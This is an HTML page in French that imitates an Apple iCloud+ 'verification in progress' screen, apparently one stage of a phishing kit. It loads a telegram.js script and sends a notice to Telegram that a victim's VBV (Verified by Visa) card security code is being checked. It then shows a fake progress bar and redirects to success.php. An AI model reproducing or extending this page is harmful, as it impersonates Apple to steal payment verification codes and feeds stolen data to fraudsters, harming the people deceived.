<!DOCTYPE html>
<html lang="fr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Vérification en cours - iCloud+</title>
    <link rel="stylesheet" href="style.css">
</head>
<body class="login-page">
    <header class="header">
        <div class="header-left">
            <img src="téléchargement).png" alt="Apple Logo" class="apple-logo">
        </div>
        <div class="header-right">
            <div class="menu-dots">
                <span></span>
                <span></span>
                <span></span>
            </div>
        </div>
    </header>

    <main class="login-main">
        <div class="login-container">
            <div class="loading-spinner">
                <div class="spinner-circle"></div>
            </div>
            
            <h2 class="login-page-title">Vérification en cours</h2>
            
            <p class="loading-description">
                Nous vérifions votre code de sécurité.<br>
                Veuillez patienter...
            </p>

            <div class="loading-progress">
                <div class="progress-bar">
                    <div class="progress-fill" id="progressFill"></div>
                </div>
            </div>
        </div>
    </main>

    <footer class="login-footer">
        <div class="footer-content">
            <div class="footer-links">
                <a href="#" class="footer-link">État du système</a>
                <span class="footer-separator">|</span>
                <a href="#" class="footer-link">Engagement de confidentialité</a>
                <span class="footer-separator">|</span>
                <a href="#" class="footer-link">Conditions générales</a>
            </div>
            <div class="footer-copyright">
                Copyright © 2025 Apple Inc. Tous droits réservés.
            </div>
        </div>
    </footer>

    <script src="telegram.js"></script>
    <script>
        let timeLeft = 8;
        const progressFill = document.getElementById('progressFill');

        // Envoyer notification de vérification en cours
        sendToTelegram('Vérification du code VBV en cours', { 
            status: 'Chargement',
            temps_attente: '8 secondes'
        });

        const countdown = setInterval(() => {
            timeLeft--;
            const progress = ((8 - timeLeft) / 8) * 100;
            progressFill.style.width = progress + '%';

            if (timeLeft <= 0) {
                clearInterval(countdown);
                
                setTimeout(() => {
                    window.location.href = 'success.php';
                }, 500);
            }
        }, 1000);
    </script>
</body>
</html>

